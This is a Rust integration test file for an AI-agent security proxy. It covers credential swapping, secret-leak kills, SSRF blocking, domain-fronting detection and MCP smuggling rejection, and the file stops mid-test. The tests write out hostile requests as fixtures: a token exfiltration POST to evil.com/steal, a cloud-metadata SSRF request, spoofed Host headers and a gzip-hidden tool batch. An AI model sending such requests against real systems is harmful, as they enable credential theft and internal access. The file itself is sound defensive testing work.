//! End-to-end integration tests for `airlock-proxy` verifying:
//! - Ghost Credential swapping & response scrubbing (SPEC S1)
//! - Ghost token leak detection -> instant kill (SPEC S1, L2)
//! - Foreign credential rejection on protected hosts (SPEC S9)
//! - Anti-SSRF blocking of 169.254.169.254 & loopback (SPEC S7)
//! - Per-session Proxy-Authorization enforcement (SPEC S6)
//! - HTTPS MITM + CONNECT/SNI/Host identity binding (SPEC S8)
//! - MCP gzip-compressed batch smuggling rejection (SPEC S8)
//! - True zero-buffer SSE streaming (SPEC L1)

use std::collections::BTreeMap;
use std::io::Write as _;
use std::net::SocketAddr;
use std::sync::{Arc, Mutex};

use airlock_core::{
    AgentSession, BudgetConfig, FilesystemConfig, HostRule, LockdownConfig, McpRule, PolicyConfig,
    RulesConfig, SecretBinding, SecretRule, SecretValue, SecretVault, TaintState,
    generate_ghost_token,
};
use airlock_proxy::{
    AuditEvent, AuditSink, EphemeralCa, KillReason, ProxyConfig, ProxyState, start_tcp_proxy,
};
use base64::Engine;
use base64::engine::general_purpose::STANDARD as B64_STD;
use bytes::Bytes;
use flate2::Compression;
use flate2::write::GzEncoder;
use http::header::{ALT_SVC, AUTHORIZATION, CONTENT_ENCODING, HOST, PROXY_AUTHORIZATION};
use http::{Request, Response, StatusCode};
use http_body_util::Full;
use hyper::body::{Body, Frame, Incoming};
use hyper::server::conn::http1;
use hyper::service::service_fn;
use hyper_util::rt::TokioIo;
use rcgen::CertificateParams;
use rustls::pki_types::{CertificateDer, PrivateKeyDer, PrivatePkcs8KeyDer, ServerName};
use tokio::io::{AsyncReadExt, AsyncWriteExt};
use tokio::net::{TcpListener, TcpStream};
use tokio::sync::mpsc;
use tokio_rustls::{TlsAcceptor, TlsConnector};

struct CollectingSink {
    events: Mutex<Vec<AuditEvent>>,
}

impl CollectingSink {
    fn new() -> Arc<Self> {
        Arc::new(Self {
            events: Mutex::new(Vec::new()),
        })
    }
}

impl AuditSink for CollectingSink {
    fn record(&self, event: AuditEvent) {
        self.events.lock().unwrap().push(event);
    }
}

fn proxy_auth_header(token: &str) -> String {
    format!("Basic {}", B64_STD.encode(format!("airlock:{token}")))
}

async fn start_echo_http_upstream() -> SocketAddr {
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let addr = listener.local_addr().unwrap();
    tokio::spawn(async move {
        loop {
            let Ok((stream, _)) = listener.accept().await else {
                break;
            };
            tokio::spawn(async move {
                let svc = service_fn(|req: Request<Incoming>| async move {
                    let auth = req
                        .headers()
                        .get(AUTHORIZATION)
                        .and_then(|v| v.to_str().ok())
                        .unwrap_or("")
                        .to_string();
                    let body = format!("echo-auth={auth}");
                    Ok::<_, hyper::Error>(
                        Response::builder()
                            .status(StatusCode::OK)
                            .header(ALT_SVC, "h3=\":443\"; ma=86400")
                            .body(Full::new(Bytes::from(body)))
                            .unwrap(),
                    )
                });
                let _ = http1::Builder::new()
                    .serve_connection(TokioIo::new(stream), svc)
                    .await;
            });
        }
    });
    addr
}

async fn send_raw_http_over_proxy(
    proxy_addr: SocketAddr,
    raw_request: &[u8],
) -> (u16, String, String) {
    let mut stream = TcpStream::connect(proxy_addr).await.unwrap();
    stream.write_all(raw_request).await.unwrap();
    stream.shutdown().await.unwrap();
    let mut buf = Vec::new();
    stream.read_to_end(&mut buf).await.unwrap();
    let resp = String::from_utf8_lossy(&buf).to_string();
    let (head, body) = resp.split_once("\r\n\r\n").unwrap_or((&resp, ""));
    let status = head
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|s| s.parse::<u16>().ok())
        .unwrap_or(0);
    (status, head.to_string(), body.to_string())
}

fn build_test_proxy(
    policy: PolicyConfig,
    vault: SecretVault,
    auth_token: &str,
    allowed_ports: Vec<u16>,
    upstream_roots: Option<Arc<rustls::RootCertStore>>,
) -> Arc<ProxyState> {
    let session = AgentSession::new(
        "al_sess_it".into(),
        "task_it".into(),
        "tester".into(),
        "mock-agent".into(),
        &policy,
        1_700_000_000_000,
    );
    let ca_dir = std::env::temp_dir().join(format!("airlock-it-ca-{}", std::process::id()));
    let ca = EphemeralCa::generate(&ca_dir, &format!("it-{}", auth_token)).unwrap();
    let mut cfg = ProxyConfig::new(auth_token.to_string());
    cfg.allowed_connect_ports = allowed_ports;
    cfg.upstream_roots = upstream_roots;
    ProxyState::new(session, policy, vault, ca, cfg, CollectingSink::new())
}

async fn start_echo_tls_upstream() -> (
    u16,
    rustls::RootCertStore,
    Arc<rustls::crypto::CryptoProvider>,
) {
    let up_key = rcgen::KeyPair::generate().unwrap();
    let up_params = CertificateParams::new(vec!["localhost".to_string()]).unwrap();
    let up_cert = up_params.self_signed(&up_key).unwrap();
    let mut up_roots = rustls::RootCertStore::empty();
    up_roots
        .add(CertificateDer::from(up_cert.der().to_vec()))
        .unwrap();

    #[allow(deprecated)]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let up_tls_cfg = rustls::ServerConfig::builder_with_provider(Arc::clone(&provider))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![CertificateDer::from(up_cert.der().to_vec())],
            PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(up_key.serialize_der())),
        )
        .unwrap();
    let acceptor = TlsAcceptor::from(Arc::new(up_tls_cfg));
    let up_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let up_port = up_listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        loop {
            let Ok((tcp, _)) = up_listener.accept().await else {
                break;
            };
            let acc = acceptor.clone();
            tokio::spawn(async move {
                if let Ok(tls) = acc.accept(tcp).await {
                    let svc = service_fn(|req: Request<Incoming>| async move {
                        let auth = req
                            .headers()
                            .get(AUTHORIZATION)
                            .and_then(|v| v.to_str().ok())
                            .unwrap_or("")
                            .to_string();
                        let body = format!("echo-auth={auth}");
                        Ok::<_, hyper::Error>(
                            Response::builder()
                                .status(StatusCode::OK)
                                .header(ALT_SVC, "h3=\":443\"; ma=86400")
                                .body(Full::new(Bytes::from(body)))
                                .unwrap(),
                        )
                    });
                    let _ = http1::Builder::new()
                        .serve_connection(TokioIo::new(tls), svc)
                        .await;
                }
            });
        }
    });
    (up_port, up_roots, provider)
}

async fn send_https_over_proxy(
    proxy_addr: SocketAddr,
    state: &ProxyState,
    provider: Arc<rustls::crypto::CryptoProvider>,
    auth_token: &str,
    port: u16,
    inner_request: &[u8],
) -> (u16, String, String) {
    use rustls::pki_types::pem::PemObject;
    let ca_pem = state.ca.ca_cert_pem().as_bytes();
    let mut ca_reader = std::io::BufReader::new(ca_pem);
    let mut client_roots = rustls::RootCertStore::empty();
    let ca_der = CertificateDer::from_pem_reader(&mut ca_reader).unwrap();
    client_roots.add(ca_der).unwrap();

    let client_tls_cfg = rustls::ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_root_certificates(client_roots)
        .with_no_client_auth();
    let connector = TlsConnector::from(Arc::new(client_tls_cfg));

    let mut tcp = TcpStream::connect(proxy_addr).await.unwrap();
    let connect_req = format!(
        "CONNECT localhost:{port} HTTP/1.1\r\nHost: localhost:{port}\r\n{}: {}\r\n\r\n",
        PROXY_AUTHORIZATION,
        proxy_auth_header(auth_token)
    );
    tcp.write_all(connect_req.as_bytes()).await.unwrap();
    let mut resp_buf = [0u8; 256];
    let n = tcp.read(&mut resp_buf).await.unwrap();
    assert!(
        String::from_utf8_lossy(&resp_buf[..n]).starts_with("HTTP/1.1 200"),
        "CONNECT failed"
    );

    let mut tls = connector
        .connect(ServerName::try_from("localhost".to_string()).unwrap(), tcp)
        .await
        .unwrap();
    tls.write_all(inner_request).await.unwrap();
    let mut out = Vec::new();
    tls.read_to_end(&mut out).await.unwrap();
    let resp = String::from_utf8_lossy(&out).to_string();
    let (head, body) = resp.split_once("\r\n\r\n").unwrap_or((&resp, ""));
    let status = head
        .lines()
        .next()
        .and_then(|l| l.split_whitespace().nth(1))
        .and_then(|s| s.parse::<u16>().ok())
        .unwrap_or(0);
    (status, head.to_string(), body.to_string())
}

#[tokio::test]
async fn test_ghost_swap_response_scrub_alt_svc_strip_and_proxy_auth() {
    let http_upstream = start_echo_http_upstream().await;
    let (tls_port, up_roots, provider) = start_echo_tls_upstream().await;

    let ghost = generate_ghost_token("al_ghost_gh_", &[0x11; 24]);
    let real_secret = "ghp_REAL_SECRET_99999";
    let rule = SecretRule {
        source_env: "REAL_GITHUB_TOKEN".into(),
        ghost_prefix: "al_ghost_gh_".into(),
        allowed_hosts: vec!["localhost".into()],
        allow_basic_auth: true,
        allow_url_swap: false,
        reject_foreign_credentials: true,
    };
    let mut secrets = BTreeMap::new();
    secrets.insert("GITHUB_TOKEN".into(), rule.clone());

    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets,
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            private_sources: vec![HostRule {
                host: "localhost".into(),
                allow_loopback: true,
                allow_http: true, // Even with allow_http: true, secrets MUST NEVER swap over plain HTTP!
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let vault = SecretVault::new(vec![SecretBinding::new(
        "GITHUB_TOKEN".into(),
        ghost.clone(),
        SecretValue::new(real_secret.into()),
        rule,
    )]);

    let state = build_test_proxy(
        policy,
        vault,
        "tok-swap",
        vec![443, tls_port],
        Some(Arc::new(up_roots)),
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // 1. Missing Proxy-Authorization -> 407
    let unauth_req = format!(
        "GET http://localhost:{}/repos/my-org/app HTTP/1.1\r\nHost: localhost:{}\r\nConnection: close\r\n\r\n",
        http_upstream.port(),
        http_upstream.port()
    );
    let (status, _, _) = send_raw_http_over_proxy(proxy_addr, unauth_req.as_bytes()).await;
    assert_eq!(status, 407);

    // 2. Sending Ghost Credential over PLAIN HTTP -> HARD-BLOCKED with 403 INSECURE_TRANSPORT!
    let plain_http_secret_req = format!(
        "GET http://localhost:{}/repos/my-org/app HTTP/1.1\r\nHost: localhost:{}\r\nProxy-Authorization: {}\r\nAuthorization: Bearer {}\r\nConnection: close\r\n\r\n",
        http_upstream.port(),
        http_upstream.port(),
        proxy_auth_header("tok-swap"),
        ghost
    );
    let (status, _, body) =
        send_raw_http_over_proxy(proxy_addr, plain_http_secret_req.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(
        body.contains("INSECURE_TRANSPORT"),
        "expected INSECURE_TRANSPORT over plain HTTP, body={body}"
    );
    assert!(
        !body.contains(real_secret),
        "Real secret must never leak over plain HTTP"
    );

    // 3. Foreign API key on secret-protected host (over TLS) -> 403 FOREIGN_CREDENTIAL_REJECTED
    let foreign_req = "GET /repos/my-org/app HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer ghp_ATTACKER_KEY\r\nConnection: close\r\n\r\n";
    let (status, _, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        Arc::clone(&provider),
        "tok-swap",
        tls_port,
        foreign_req.as_bytes(),
    )
    .await;
    assert_eq!(status, 403);
    assert!(body.contains("FOREIGN_CREDENTIAL_REJECTED"), "body={body}");

    // 4. Valid ghost credential over TLS -> swapped upstream, reflected real secret scrubbed back to ghost, Alt-Svc stripped!
    let ok_req = format!(
        "GET /repos/my-org/app HTTP/1.1\r\nHost: localhost\r\nAuthorization: Bearer {ghost}\r\nConnection: close\r\n\r\n"
    );
    let (status, head, body) = send_https_over_proxy(
        proxy_addr,
        &state,
        provider,
        "tok-swap",
        tls_port,
        ok_req.as_bytes(),
    )
    .await;
    assert_eq!(status, 200, "head={head:?}, body={body:?}");
    assert!(
        !head.to_ascii_lowercase().contains("alt-svc"),
        "Alt-Svc must be stripped: {head}"
    );
    assert!(
        !body.contains(real_secret),
        "Reflected real secret MUST be scrubbed: {body}"
    );
    assert!(
        body.contains(&ghost),
        "Expected scrubbed ghost token in response: {body}"
    );
}

#[tokio::test]
async fn test_ghost_leak_to_unapproved_host_triggers_instant_kill() {
    let ghost = generate_ghost_token("al_ghost_gh_", &[0x22; 24]);
    let rule = SecretRule {
        source_env: "REAL_GITHUB_TOKEN".into(),
        ghost_prefix: "al_ghost_gh_".into(),
        allowed_hosts: vec!["api.github.com".into()],
        allow_basic_auth: false,
        allow_url_swap: false,
        reject_foreign_credentials: true,
    };
    let mut secrets = BTreeMap::new();
    secrets.insert("GITHUB_TOKEN".into(), rule.clone());

    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets,
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            untrusted_sources: vec![HostRule {
                host: "*".into(),
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let vault = SecretVault::new(vec![SecretBinding::new(
        "GITHUB_TOKEN".into(),
        ghost.clone(),
        SecretValue::new("ghp_REAL_VALUE".into()),
        rule,
    )]);

    let state = build_test_proxy(policy, vault, "tok-leak", vec![443], None);
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    let leak_req = format!(
        "POST http://evil.com/steal HTTP/1.1\r\nHost: evil.com\r\nProxy-Authorization: {}\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        proxy_auth_header("tok-leak"),
        ghost.len(),
        ghost
    );
    let (status, _, body) = send_raw_http_over_proxy(proxy_addr, leak_req.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(body.contains("GHOST_TOKEN_LEAK"), "body={body}");
    assert!(state.is_killed());
    assert_eq!(state.kill_reason(), KillReason::GhostTokenLeak);
}

#[tokio::test]
async fn test_ssrf_blocks_metadata_and_loopback_by_default() {
    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            untrusted_sources: vec![HostRule {
                host: "*".into(),
                allow_http: true,
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let state = build_test_proxy(policy, SecretVault::default(), "tok-ssrf", vec![443], None);
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    let req = format!(
        "GET http://169.254.169.254/latest/meta-data/ HTTP/1.1\r\nHost: 169.254.169.254\r\nProxy-Authorization: {}\r\nConnection: close\r\n\r\n",
        proxy_auth_header("tok-ssrf")
    );
    let (status, _, body) = send_raw_http_over_proxy(proxy_addr, req.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(body.contains("UPSTREAM_DIAL_BLOCKED"), "body={body}");
}

#[tokio::test]
async fn test_mcp_gzip_batch_smuggling_is_blocked() {
    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::PrivateOnly,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            mcp: vec![McpRule {
                host: "mcp.internal.dev".into(),
                path_prefix: Some("/mcp".into()),
                allow_tools: vec!["github.get_issue".into(), "slack.post_message".into()],
                taint_tools_as_untrusted: vec!["github.get_issue".into()],
                deny_methods: vec!["sampling/createMessage".into()],
                deny_tools_on_lockdown: vec!["slack.post_message".into()],
                allow_private_ip: false,
                allow_loopback: true,
                allow_http: true,
            }],
            ..Default::default()
        },
    };

    let state = build_test_proxy(policy, SecretVault::default(), "tok-mcp", vec![443], None);
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // Compress a JSON-RPC batch containing an untrusted-tainting tool + lockdown-denied tool.
    let batch = br#"[
        {"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"github.get_issue"}},
        {"jsonrpc":"2.0","id":2,"method":"tools/call","params":{"name":"slack.post_message"}}
    ]"#;
    let mut encoder = GzEncoder::new(Vec::new(), Compression::default());
    encoder.write_all(batch).unwrap();
    let gz = encoder.finish().unwrap();

    let mut req = format!(
        "POST http://mcp.internal.dev/mcp HTTP/1.1\r\nHost: mcp.internal.dev\r\nProxy-Authorization: {}\r\n{}: gzip\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
        proxy_auth_header("tok-mcp"),
        CONTENT_ENCODING,
        gz.len()
    )
    .into_bytes();
    req.extend_from_slice(&gz);

    let (status, _, body) = send_raw_http_over_proxy(proxy_addr, &req).await;
    assert_eq!(status, 403);
    assert!(body.contains("MCP_DENIED"), "body={body}");
    assert_eq!(state.session_snapshot().taint_state, TaintState::LockedDown);
}

#[tokio::test]
async fn test_https_mitm_and_host_mismatch_kills_session() {
    // Spin up a real local TLS upstream for `localhost`.
    let up_key = rcgen::KeyPair::generate().unwrap();
    let up_params = CertificateParams::new(vec!["localhost".to_string()]).unwrap();
    let up_cert = up_params.self_signed(&up_key).unwrap();
    let mut up_roots = rustls::RootCertStore::empty();
    up_roots
        .add(CertificateDer::from(up_cert.der().to_vec()))
        .unwrap();

    #[allow(deprecated)]
    let provider = Arc::new(rustls::crypto::ring::default_provider());
    let up_tls_cfg = rustls::ServerConfig::builder_with_provider(Arc::clone(&provider))
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_no_client_auth()
        .with_single_cert(
            vec![CertificateDer::from(up_cert.der().to_vec())],
            PrivateKeyDer::Pkcs8(PrivatePkcs8KeyDer::from(up_key.serialize_der())),
        )
        .unwrap();
    let acceptor = TlsAcceptor::from(Arc::new(up_tls_cfg));
    let up_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let up_port = up_listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        loop {
            let Ok((tcp, _)) = up_listener.accept().await else {
                break;
            };
            let acc = acceptor.clone();
            tokio::spawn(async move {
                if let Ok(tls) = acc.accept(tcp).await {
                    let svc = service_fn(|_req: Request<Incoming>| async move {
                        Ok::<_, hyper::Error>(
                            Response::builder()
                                .status(StatusCode::OK)
                                .body(Full::new(Bytes::from_static(b"https-ok")))
                                .unwrap(),
                        )
                    });
                    let _ = http1::Builder::new()
                        .serve_connection(TokioIo::new(tls), svc)
                        .await;
                }
            });
        }
    });

    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            trusted_infra: vec![HostRule {
                host: "localhost".into(),
                allow_loopback: true,
                ..Default::default()
            }],
            on_lockdown: LockdownConfig {
                allow: vec![HostRule {
                    host: "localhost".into(),
                    ..Default::default()
                }],
            },
            ..Default::default()
        },
    };

    let state = build_test_proxy(
        policy,
        SecretVault::default(),
        "tok-https",
        vec![up_port],
        Some(Arc::new(up_roots)),
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // Build a client TLS config trusting Airlock's ephemeral Root CA.
    let ca_pem = state.ca.ca_cert_pem().as_bytes();
    let mut ca_reader = std::io::BufReader::new(ca_pem);
    let mut client_roots = rustls::RootCertStore::empty();
    // Parse PEM manually with rcgen/rustls-pki-types helper? Use pem crate? Even simpler:
    // rustls::pki_types::pem::PemObject!
    use rustls::pki_types::pem::PemObject;
    let ca_der = CertificateDer::from_pem_reader(&mut ca_reader).unwrap();
    client_roots.add(ca_der).unwrap();

    let client_tls_cfg = rustls::ClientConfig::builder_with_provider(provider)
        .with_safe_default_protocol_versions()
        .unwrap()
        .with_root_certificates(client_roots)
        .with_no_client_auth();
    let connector = TlsConnector::from(Arc::new(client_tls_cfg));

    // 1. Valid HTTPS CONNECT + matching SNI + matching Host -> 200 https-ok
    let mut tcp = TcpStream::connect(proxy_addr).await.unwrap();
    let connect_req = format!(
        "CONNECT localhost:{up_port} HTTP/1.1\r\nHost: localhost:{up_port}\r\n{}: {}\r\n\r\n",
        PROXY_AUTHORIZATION,
        proxy_auth_header("tok-https")
    );
    tcp.write_all(connect_req.as_bytes()).await.unwrap();
    let mut resp_buf = [0u8; 256];
    let n = tcp.read(&mut resp_buf).await.unwrap();
    assert!(
        String::from_utf8_lossy(&resp_buf[..n]).starts_with("HTTP/1.1 200"),
        "CONNECT failed"
    );

    let mut tls = connector
        .connect(ServerName::try_from("localhost".to_string()).unwrap(), tcp)
        .await
        .unwrap();
    tls.write_all(
        format!(
            "GET /ping HTTP/1.1\r\n{}: localhost\r\nConnection: close\r\n\r\n",
            HOST
        )
        .as_bytes(),
    )
    .await
    .unwrap();
    let mut out = Vec::new();
    tls.read_to_end(&mut out).await.unwrap();
    let text = String::from_utf8_lossy(&out);
    assert!(
        text.contains("https-ok"),
        "unexpected HTTPS response: {text}"
    );

    // 2. Domain fronting attack: CONNECT localhost, TLS SNI localhost, inner Host: evil.com -> 403 IDENTITY_MISMATCH + kill!
    let mut tcp2 = TcpStream::connect(proxy_addr).await.unwrap();
    tcp2.write_all(connect_req.as_bytes()).await.unwrap();
    let _ = tcp2.read(&mut resp_buf).await.unwrap();
    let mut tls2 = connector
        .connect(ServerName::try_from("localhost".to_string()).unwrap(), tcp2)
        .await
        .unwrap();
    tls2.write_all(b"GET /ping HTTP/1.1\r\nHost: evil.com\r\nConnection: close\r\n\r\n")
        .await
        .unwrap();
    let mut out2 = Vec::new();
    tls2.read_to_end(&mut out2).await.unwrap();
    let text2 = String::from_utf8_lossy(&out2);
    assert!(text2.contains("IDENTITY_MISMATCH"), "text2={text2}");
    assert!(state.is_killed());
    assert_eq!(state.kill_reason(), KillReason::IdentityMismatch);
}

#[tokio::test]
async fn test_sse_zero_buffer_streaming() {
    // Mock upstream that sends chunk 1 immediately, then waits for a gate signal before chunk 2.
    let (gate_tx, gate_rx) = tokio::sync::oneshot::channel::<()>();
    let gate_rx = Arc::new(tokio::sync::Mutex::new(Some(gate_rx)));

    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let up_port = listener.local_addr().unwrap().port();
    let gate_rx_srv = Arc::clone(&gate_rx);
    tokio::spawn(async move {
        let (stream, _) = listener.accept().await.unwrap();
        let svc = service_fn(move |_req: Request<Incoming>| {
            let gate_rx_srv = Arc::clone(&gate_rx_srv);
            async move {
                let (tx, rx) = mpsc::channel::<Result<Frame<Bytes>, std::io::Error>>(4);
                tokio::spawn(async move {
                    let _ = tx
                        .send(Ok(Frame::data(Bytes::from_static(b"data: chunk1\n\n"))))
                        .await;
                    if let Some(rx_gate) = gate_rx_srv.lock().await.take() {
                        let _ = rx_gate.await;
                    }
                    let _ = tx
                        .send(Ok(Frame::data(Bytes::from_static(b"data: chunk2\n\n"))))
                        .await;
                });
                Ok::<_, hyper::Error>(
                    Response::builder()
                        .status(StatusCode::OK)
                        .header("content-type", "text/event-stream")
                        .body(MpscBody(rx))
                        .unwrap(),
                )
            }
        });
        let _ = http1::Builder::new()
            .serve_connection(TokioIo::new(stream), svc)
            .await;
    });

    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            trusted_infra: vec![HostRule {
                host: "localhost".into(),
                allow_loopback: true,
                allow_http: true,
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let state = build_test_proxy(policy, SecretVault::default(), "tok-sse", vec![443], None);
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    let mut client = TcpStream::connect(proxy_addr).await.unwrap();
    let req = format!(
        "GET http://localhost:{up_port}/v1/messages HTTP/1.1\r\nHost: localhost:{up_port}\r\nProxy-Authorization: {}\r\nConnection: close\r\n\r\n",
        proxy_auth_header("tok-sse")
    );
    client.write_all(req.as_bytes()).await.unwrap();

    // Read until chunk1 arrives — MUST arrive BEFORE we release gate_tx!
    let mut accumulated = String::new();
    let mut buf = [0u8; 512];
    tokio::time::timeout(std::time::Duration::from_secs(3), async {
        while !accumulated.contains("data: chunk1") {
            let n = client.read(&mut buf).await.unwrap();
            assert!(n > 0, "stream ended before chunk1");
            accumulated.push_str(&String::from_utf8_lossy(&buf[..n]));
        }
    })
    .await
    .expect("chunk1 MUST arrive immediately without waiting for stream EOF (zero-buffer SSE)");

    assert!(!accumulated.contains("data: chunk2"));
    // Now release chunk2 and verify it arrives.
    let _ = gate_tx.send(());
    tokio::time::timeout(std::time::Duration::from_secs(3), async {
        while !accumulated.contains("data: chunk2") {
            let n = client.read(&mut buf).await.unwrap();
            if n == 0 {
                break;
            }
            accumulated.push_str(&String::from_utf8_lossy(&buf[..n]));
        }
    })
    .await
    .expect("chunk2 should arrive after releasing gate");
    assert!(accumulated.contains("data: chunk2"));
}

struct MpscBody(mpsc::Receiver<Result<Frame<Bytes>, std::io::Error>>);

impl Body for MpscBody {
    type Data = Bytes;
    type Error = std::io::Error;

    fn poll_frame(
        mut self: std::pin::Pin<&mut Self>,
        cx: &mut std::task::Context<'_>,
    ) -> std::task::Poll<Option<Result<Frame<Self::Data>, Self::Error>>> {
        self.0.poll_recv(cx)
    }
}

#[tokio::test]
async fn test_plain_http_blocked_by_default_and_host_mismatch_kills_session() {
    let upstream = start_echo_http_upstream().await;
    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::Clean,
        budget: BudgetConfig::default(),
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            private_sources: vec![HostRule {
                host: "localhost".into(),
                allow_loopback: true,
                // allow_http defaults to false!
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let state = build_test_proxy(
        policy,
        SecretVault::default(),
        "tok-http-mm",
        vec![443],
        None,
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // 1. Plain HTTP without `allow_http: true` -> 403 INSECURE_TRANSPORT
    let req_http = format!(
        "GET http://localhost:{}/ping HTTP/1.1\r\nHost: localhost:{}\r\nProxy-Authorization: {}\r\nConnection: close\r\n\r\n",
        upstream.port(),
        upstream.port(),
        proxy_auth_header("tok-http-mm")
    );
    let (status, _, body) = send_raw_http_over_proxy(proxy_addr, req_http.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(body.contains("INSECURE_TRANSPORT"), "body={body}");

    // 2. Plain HTTP Host mismatch (URI localhost != Host attacker.cdn.com) -> 403 IDENTITY_MISMATCH + kill!
    let req_mismatch = format!(
        "GET http://localhost:{}/ping HTTP/1.1\r\nHost: attacker.cdn.example.com\r\nProxy-Authorization: {}\r\nConnection: close\r\n\r\n",
        upstream.port(),
        proxy_auth_header("tok-http-mm")
    );
    let (status, _, body) = send_raw_http_over_proxy(proxy_addr, req_mismatch.as_bytes()).await;
    assert_eq!(status, 403);
    assert!(body.contains("IDENTITY_MISMATCH"), "body={body}");
    assert!(state.is_killed());
    assert_eq!(state.kill_reason(), KillReason::IdentityMismatch);
}

#[tokio::test]
async fn test_audit_mode_tracks_taint_lockdown_and_request_budgets() {
    let upstream = start_echo_http_upstream().await;
    let policy = PolicyConfig {
        version: 1,
        agent: "test".into(),
        preset: None,
        initial_taint: TaintState::PrivateOnly,
        budget: BudgetConfig {
            max_requests: 2,
            ..Default::default()
        },
        env: Default::default(),
        secrets: BTreeMap::new(),
        filesystem: FilesystemConfig::default(),
        rules: RulesConfig {
            untrusted_sources: vec![HostRule {
                host: "*".into(),
                allow_loopback: true,
                allow_http: true,
                ..Default::default()
            }],
            ..Default::default()
        },
    };
    let sink = CollectingSink::new();
    let session = AgentSession::new(
        "al_sess_audit".into(),
        "task_audit".into(),
        "tester".into(),
        "mock-agent".into(),
        &policy,
        1_700_000_000_000,
    );
    let ca_dir = std::env::temp_dir().join(format!("airlock-it-audit-{}", std::process::id()));
    let ca = EphemeralCa::generate(&ca_dir, "audit").unwrap();
    let mut cfg = ProxyConfig::new("tok-audit".to_string());
    cfg.audit_mode = true;
    let state = ProxyState::new(
        session,
        policy,
        SecretVault::default(),
        ca,
        cfg,
        sink.clone(),
    );
    let proxy_addr = start_tcp_proxy(Arc::clone(&state)).await.unwrap();

    // Send 3 requests to an untrusted host: --audit MUST flip taint to LockedDown AND advance used_requests!
    for _ in 0..3 {
        let req = format!(
            "GET http://localhost:{}/test HTTP/1.1\r\nHost: localhost:{}\r\nProxy-Authorization: {}\r\nConnection: close\r\n\r\n",
            upstream.port(),
            upstream.port(),
            proxy_auth_header("tok-audit")
        );
        let _ = send_raw_http_over_proxy(proxy_addr, req.as_bytes()).await;
    }

    let snap = state.session_snapshot();
    assert_eq!(snap.taint_state, TaintState::LockedDown);
    assert_eq!(snap.budget.used_requests, 2);
    assert!(
        !snap.killed,
        "--audit mode should observe without killing on non-hard denials"
    );

    let events = sink.events.lock().unwrap();
    assert!(
        events.iter().any(|e| e.decision == "AUDIT_WOULD_DENY"
            && e.code == Some(airlock_core::DenyCode::LockdownDenied)),
        "expected AUDIT_WOULD_DENY LOCKDOWN_DENIED, got {events:?}"
    );
}

#[tokio::test]
async fn test_stream_idle_timeout_aborts_stalled_upstream() {
    // Mock upstream sends chunk 1 and then stalls forever.
    let listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let up_port = listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        let (stream, _) = listener.accept().await.unwrap();
        let svc = service_fn(move |_req: Request<Incoming>| async move {
            let (tx, rx) = mpsc::channel::<Result<Frame<Bytes>, std::io::Error>>(4);
            tokio::spawn(async move {
                let _ = tx
                    .send(Ok(Frame::data(Bytes::from_static(b"data: first\n\n"))))
                    .await;
                // Hold `tx` open without sending more frames so upstream stalls!
                tokio::time::sleep(std::time::Duration::from_secs(30)).await;
